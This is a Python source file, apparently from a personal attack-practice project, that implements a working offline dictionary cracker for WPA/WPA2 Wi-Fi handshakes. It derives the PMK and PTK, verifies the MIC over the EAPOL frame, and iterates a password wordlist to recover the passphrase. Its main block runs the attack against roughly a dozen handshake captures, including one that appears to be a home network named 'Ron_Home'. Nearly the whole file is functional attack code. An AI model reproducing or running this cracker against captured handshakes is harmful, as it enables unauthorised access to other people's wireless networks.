
import hashlib
import hmac
import struct

path = "networks\\attacks\\Aircrack-ng\\passwords.txt"


class WiFiVerifier:
    def _custom_prf512(self, key: bytes, label: bytes, data: bytes) -> bytes:
        """
        Key expansion function (PRF-512) to generate the PTK from the PMK.
        """
        blen = 64
        i = 0
        R = b""
        while len(R) < blen:
            hmac_sha1 = hmac.new(key, label + b"\x00" + data + bytes([i]), hashlib.sha1)
            R += hmac_sha1.digest()
            i += 1
        return R[:blen]

    def _prepare_eapol_frame(self, eapol_frame: bytes) -> tuple[bytes, int]:
        """
        Validates the EAPOL-Key structure, trims trailing bytes, extracts the key
        descriptor version, and zeroes out the MIC field.
        """
        if len(eapol_frame) < 99:
            raise ValueError("EAPOL frame is too short to be a valid EAPOL-Key message")

        _version, packet_type, body_len = struct.unpack("!BBH", eapol_frame[:4])
        if packet_type != 3:  # 3 == EAPOL-Key
            raise ValueError(f"Expected EAPOL-Key (type 3), got type {packet_type}")

        total_eapol_len = 4 + body_len
        if len(eapol_frame) < total_eapol_len:
            raise ValueError("Truncated EAPOL frame")
        eapol_frame = eapol_frame[:total_eapol_len]

        key_info = int.from_bytes(eapol_frame[5:7], byteorder="big")
        key_version = key_info & 0x0007

        mic_offset = 81
        mic_len = 16

        key_data_len_offset = mic_offset + mic_len
        key_data_len = int.from_bytes(
            eapol_frame[key_data_len_offset : key_data_len_offset + 2], byteorder="big"
        )
        if key_data_len_offset + 2 + key_data_len != total_eapol_len:
            raise ValueError("EAPOL Key Data length mismatch with frame structure")

        zeroed_eapol = (
            eapol_frame[:mic_offset]
            + (b"\x00" * mic_len)
            + eapol_frame[mic_offset + mic_len :]
        )
        return zeroed_eapol, key_version

    def check_pass(self, password: str, cyper_msg: dict, arg=None) -> bool:
        """
        Verifies a password against handshake data by automatically detecting the protocol version
        (WPA or WPA2) from the EAPOL frame itself.
        """
        # 1. Convert handshake data to byte arrays
        ssid = cyper_msg["ssid"].encode("utf-8")
        ap_mac = bytes.fromhex(cyper_msg["ap_mac"].replace(":", ""))
        client_mac = bytes.fromhex(cyper_msg["client_mac"].replace(":", ""))
        anonce = bytes.fromhex(cyper_msg["anonce"])
        snonce = bytes.fromhex(cyper_msg["snonce"])
        target_mic = bytes.fromhex(cyper_msg["mic"])
        raw_eapol_frame = bytes.fromhex(cyper_msg["eapol_frame"])

        # 2. Validate EAPOL structure, zero out the MIC, and detect protocol version
        zeroed_eapol, key_version = self._prepare_eapol_frame(raw_eapol_frame)

        # 3. Calculate the PMK (identical in WPA and WPA2)
        pmk = hashlib.pbkdf2_hmac(
            hash_name="sha1",
            password=password.encode("utf-8"),
            salt=ssid,
            iterations=4096,
            dklen=32,
        )

        # 4. Sort MAC addresses and nonces, and derive the PTK
        mac_pair = min(ap_mac, client_mac) + max(ap_mac, client_mac)
        nonce_pair = min(anonce, snonce) + max(anonce, snonce)
        data = mac_pair + nonce_pair

        ptk = self._custom_prf512(pmk, b"Pairwise key expansion", data)
        kck = ptk[:16]  # The first 16 bytes are the Key Confirmation Key (KCK)

        # 5. Calculate the MIC over the zeroed EAPOL frame
        if key_version == 1:
            # Version 1 = WPA (TKIP) -> HMAC-MD5 signature
            calculated_mic = hmac.new(kck, zeroed_eapol, hashlib.md5).digest()
        elif key_version == 2:
            # Version 2 = WPA2 (CCMP/AES) -> HMAC-SHA1 signature (truncated to 16 bytes)
            calculated_mic = hmac.new(kck, zeroed_eapol, hashlib.sha1).digest()[:16]
        else:
            raise ValueError(f"Unsupported Key Descriptor Version: {key_version}")

        # 6. Secure constant-time comparison
        return hmac.compare_digest(calculated_mic, target_mic)

def get_list(path=path):
    try:
        with open(path,"r") as file:
            return file.read().split("\n")
    except FileNotFoundError:
        print(f"Error: Password list file '{path}' not found.")
    return []

def gen_pass(cyper_msg,list_path = path,check_pass_func = None,arg = None,start_index = 0):
    if check_pass_func is None:
        verifier = WiFiVerifier()
        check_pass_func = verifier.check_pass
    
    top_pass_list = get_list(list_path)[start_index:]
    x = start_index + 1
    for password in top_pass_list:
        password = password.strip()
        if check_pass_func(password,cyper_msg,arg):
            return password
        if x % 100000 == 0:
            print(f"[-] Tried {x} passwords so far...")
        x += 1

    return None




if __name__ == "__main__":
    verifier = WiFiVerifier()
    # Mathematically valid test data for password "password123" and network "TestNet"
    cyper_msg = {
        "ssid": "TestNet",
        "ap_mac": "00:11:22:33:44:55",
        "client_mac": "66:77:88:99:aa:bb",
        "anonce": "0102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f20",
        "snonce": "201f1e1d1c1b1a191817161514131211100f0e0d0c0b0a090807060504030201",
        "mic": "4f4bf09b7791abfdbffd64056464f953",
        "eapol_frame": (
            "0103005f02010a00000000000000000001"
            "201f1e1d1c1b1a191817161514131211100f0e0d0c0b0a090807060504030201"
            "0000000000000000000000000000000000000000000000000000000000000000"
            "000000000000000000000000000000000000"
        )
    }

    cy_msg = {'ssid': 'Coherer', 'ap_mac': '00:0c:41:82:b2:55', 'client_mac': '00:0d:93:82:36:3a', 'anonce': '3e8e967dacd960324cac5b6aa721235bf57b949771c867989f49d04ed47c6933', 'snonce': 'cdf405ceb9d889ef3dec42609828fae546b7add7baecbb1a394eac5214b1d386', 'mic': 'a462a7029ad5ba30b6af0df391988e45', 'eapol_frame': '0203007502010a00100000000000000000cdf405ceb9d889ef3dec42609828fae546b7add7baecbb1a394eac5214b1d386000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac020100000fac040100000fac020000'}

    cyp_msg = {'ssid': 'Ron_Home', 'ap_mac': '30:b5:c2:11:de:2a', 'client_mac': '5c:51:88:31:a0:3b', 'anonce': 'b3e35f3aa9be30f872e744247d1ea201e973f0473354b53329b7d0c247d6de78', 'snonce': 'cccd85f069ee012ae48c5dc5796fc3b0c0389ab0822573eea5c5c78421bcf345', 'mic': '36d93cc4e7c54219dfed4bda0128db67', 'eapol_frame': '0103007502010a0000000000000000000acccd85f069ee012ae48c5dc5796fc3b0c0389ab0822573eea5c5c78421bcf345000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac020000'}
    # Direct check of a single password (should print True)
    print(cyper_msg["ssid"])
    print("Direct check ('password123'):", verifier.check_pass("password123", cyper_msg))
    print("Direct check ('wrongpass'):  ", verifier.check_pass("wrongpass", cyper_msg))
    # Run the scan on the password list from your file
    found = gen_pass(cyper_msg, path, verifier.check_pass)
    print("Found password from list:", found)

    print(cy_msg["ssid"])
    print("Direct check ('Induction'):", verifier.check_pass("Induction", cy_msg))
    print("Direct check ('password123'):  ", verifier.check_pass("password123", cy_msg))
    found = gen_pass(cy_msg, path, verifier.check_pass)
    print("Found password from list:", found)

    #print(cyp_msg["ssid"])
    #print("Direct check ('12345678'):", verifier.check_pass("12345678", cyp_msg))
    #found = gen_pass(cyp_msg, path, verifier.check_pass)
    #print("Found password from list:", found)


    msg = {'ssid': 'ikeriri-5g', 'ap_mac': '50:0f:80:70:18:d0', 'client_mac': '40:40:a7:50:73:db', 'anonce': '15adf473164f43a34f211ebc34495b588af5b915c0dd4478f5fbc89d2f7bd0fa', 'snonce': '1b9717293f9d9d6979d94b36dbc9d83418bbce09f72edc1e1ae4fd79821ffda4', 'mic': '2f8e7921e572afd75a7c898e625ffb43', 'eapol_frame': '0103007502010a000000000000000000011b9717293f9d9d6979d94b36dbc9d83418bbce09f72edc1e1ae4fd79821ffda4000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac023c00'}
    print(msg["ssid"])
    print("Direct check ('wireshark'):", verifier.check_pass("wireshark", msg))
    print("Direct check ('12345678'):", verifier.check_pass("12345678", msg))
    found = gen_pass(msg, path, verifier.check_pass)
    print("Found password from list:", found)


    msg = {'ssid': 'Harkonen', 'ap_mac': '00:14:6c:7e:40:80', 'client_mac': '00:13:46:fe:32:0c', 'anonce': '225854b0444de3af06d1492b852984f04cf6274c0e3218b8681756864db7a055', 'snonce': '59168bc3a5df18d71efb6423f340088dab9e1ba2bbc58659e07b3764b0de8570', 'mic': 'd5355382b8a9b806dcaf99cdaf564eb6', 'eapol_frame': '0103007502010a0010000000000000000159168bc3a5df18d71efb6423f340088dab9e1ba2bbc58659e07b3764b0de8570000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac020100'}
    print(msg["ssid"])    
    print("Direct check ('12345678'):", verifier.check_pass("12345678", msg))
    print("Direct check ('passw'):", verifier.check_pass("passw", msg))
    found = gen_pass(msg, path, verifier.check_pass)
    print("Found password from list:", found)


    msg = {'ssid': 'test-wnm-rsn', 'ap_mac': '02:00:00:00:03:00', 'client_mac': '02:00:00:00:00:00', 'anonce': '0fc8136c581130fc7b7ae01c35463f0c41d27f8a172f420fc74aa021ac4ca10d', 'snonce': 'a0f9ee918d283ba076e71850d8a68f0b370efa1a9f4bf7afe39cb4ecc26f3f28', 'mic': 'd3d271caef415a1d528c34cf036ed18a', 'eapol_frame': '0103007502010a00000000000000000001a0f9ee918d283ba076e71850d8a68f0b370efa1a9f4bf7afe39cb4ecc26f3f28000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac020000'}
    print(msg["ssid"])    
    print("Direct check ('12345678'):", verifier.check_pass("12345678", msg))
    print("Direct check ('test'):", verifier.check_pass("passw", msg))
    found = gen_pass(msg, path, verifier.check_pass)
    print("Found password from list:", found)


    msg = {'ssid': 'teddy', 'ap_mac': '00:14:6c:7e:40:80', 'client_mac': '00:0f:b5:88:ac:82', 'anonce': '7f752df00ed1f1782c2ecb5fe0d52083513fb26d4d77658d8c27b4fccfb8d41a', 'snonce': 'b4de4d2ed5af65f2143593c6adae64bdb880cbffa370d32eaea1a81407efd849', 'mic': 'ae838aad755c161d0887cd2cf38cae60', 'eapol_frame': '01030077fe010900200000000000000001b4de4d2ed5af65f2143593c6adae64bdb880cbffa370d32eaea1a81407efd8490000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000018dd160050f20101000050f20201000050f20201000050f202'}
    print(msg["ssid"])    
    print("Direct check ('44445555'):", verifier.check_pass("44445555", msg))
    print("Direct check ('biscotte'):", verifier.check_pass("biscotte", msg))
    found = gen_pass(msg, path, verifier.check_pass, start_index=30000)
    print("Found password from list:", found)


    msg = {'ssid': 'linksys', 'ap_mac': '00:0b:86:c2:a4:85', 'client_mac': '00:13:ce:55:98:ef', 'anonce': '579bfba6d15d24e1dbed0f45c2620927fa0f62df66c79b17001414ad08549c0f', 'snonce': 'e8dfa16b8769957d8249a4ec68d2b7641d3782162ef0dc37b014cc48343e8dd6', 'mic': '6d45f3538ead8eca5598c260eefe6f51', 'eapol_frame': '01030079fe010900000000000000000001e8dfa16b8769957d8249a4ec68d2b7641d3782162ef0dc37b014cc48343e8dd6000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001add180050f20101000050f20201000050f20201000050f2022a00'}
    print(msg["ssid"])    
    print("Direct check ('dictionary'):", verifier.check_pass("dictionary", msg))
    print("Direct check ('passw'):", verifier.check_pass("passw", msg))
    found = gen_pass(msg, path, verifier.check_pass)
    print("Found password from list:", found)
    

    msg = {'ssid': '0719', 'ap_mac': '00:1d:0f:5d:d0:ee', 'client_mac': '60:fe:c5:98:a1:f3', 'anonce': '6e4529be252b6c1ca8bc1db7e9cd5bfbf9d4f9297d8a1c552343de4dc428e73e', 'snonce': 'f1518a8e5714475a75a2ad112ee7773a73aa3aa1d508af757ba8457cd4184186', 'mic': '7519c5f33e335823ca4ba185fb46c02a', 'eapol_frame': '0103007502010a00100000000000000001f1518a8e5714475a75a2ad112ee7773a73aa3aa1d508af757ba8457cd4184186000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac020100000fac040100000fac020c00'}
    print(msg["ssid"])    
    print("Direct check ('88888888'):", verifier.check_pass("88888888", msg))
    print("Direct check ('passw'):", verifier.check_pass("passw", msg))
    found = gen_pass(msg, path, verifier.check_pass)
    print("Found password from list:", found)


    msg = {'ssid': 'linksys', 'ap_mac': '00:0b:86:c2:a4:85', 'client_mac': '00:13:ce:55:98:ef', 'anonce': '1a9bdf0cc89e5e3220f71aa74fe32df65bb8c1c5b8664b9d98aef709b9644d29', 'snonce': 'e8dfa16b8769957d8249a4ec68d2b7641d3782162ef0dc37b014cc48343e8dd2', 'mic': '56f98b98da5d55e3be396b43c7eb012a', 'eapol_frame': '0103007502010a00000000000000000001e8dfa16b8769957d8249a4ec68d2b7641d3782162ef0dc37b014cc48343e8dd2000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001630140100000fac040100000fac040100000fac022800'}
    print(msg["ssid"])    
    print("Direct check ('12345678'):", verifier.check_pass("12345678", msg))
    print("Direct check ('passw'):", verifier.check_pass("passw", msg))
    found = gen_pass(msg, path, verifier.check_pass, start_index=5500000)
    print("Found password from list:", found)


    msg = {'ssid': 'Gone_Surfing', 'ap_mac': '00:5f:67:4f:6a:1a', 'client_mac': '1c:bf:ce:17:b0:be', 'anonce': '5706027aa040608050dc586732df808c567a92ee786f02057a9f1ae91a9f93f2', 'snonce': 'b80471c3a874ae834335dc73b4cedc43cb43042e9859d2e711cd0c60ea87e51c', 'mic': 'bfb26d269f26c015b67fbe97450ccbc2', 'eapol_frame': '0103007702010900000000000000000001b80471c3a874ae834335dc73b4cedc43cb43042e9859d2e711cd0c60ea87e51c000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000001830160100000fac020100000fac020100000fac0200000000'}
    print(msg["ssid"])    
    print("Direct check ('mickeymouse'):", verifier.check_pass("mickeymouse", msg))
    print("Direct check ('micke'):", verifier.check_pass("micke", msg))
    found = gen_pass(msg, path, verifier.check_pass, start_index=300000)
    print("Found password from list:", found) 
        
        
    msg = {'ssid': 'test', 'ap_mac': '00:0d:93:eb:b0:8c', 'client_mac': '00:09:5b:91:53:5d', 'anonce': '54adc644966dc8423d44364a1de9ec22415522bd0555ee718f8a53b8d679470c', 'snonce': 'fe5f0c5b5423815f35fe606720bbb9466d8601a8b4493af4cf5a0317f38c8387', 'mic': '28a8c895b717e57227b6a7eee3e53445', 'eapol_frame': '01030077fe010900200000000000000000fe5f0c5b5423815f35fe606720bbb9466d8601a8b4493af4cf5a0317f38c83870000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000018dd160050f20101000050f20201000050f20201000050f2021c7f0188'}
    print(msg["ssid"])    
    print("Direct check ('biscotte'):", verifier.check_pass("biscotte", msg))
    print("Direct check ('BISCOTTE'):", verifier.check_pass("BISCOTTE", msg))
    found = gen_pass(msg, path, verifier.check_pass, start_index=200000)
    print("Found password from list:", found) 
    input("Press Enter to continue...")



    

    
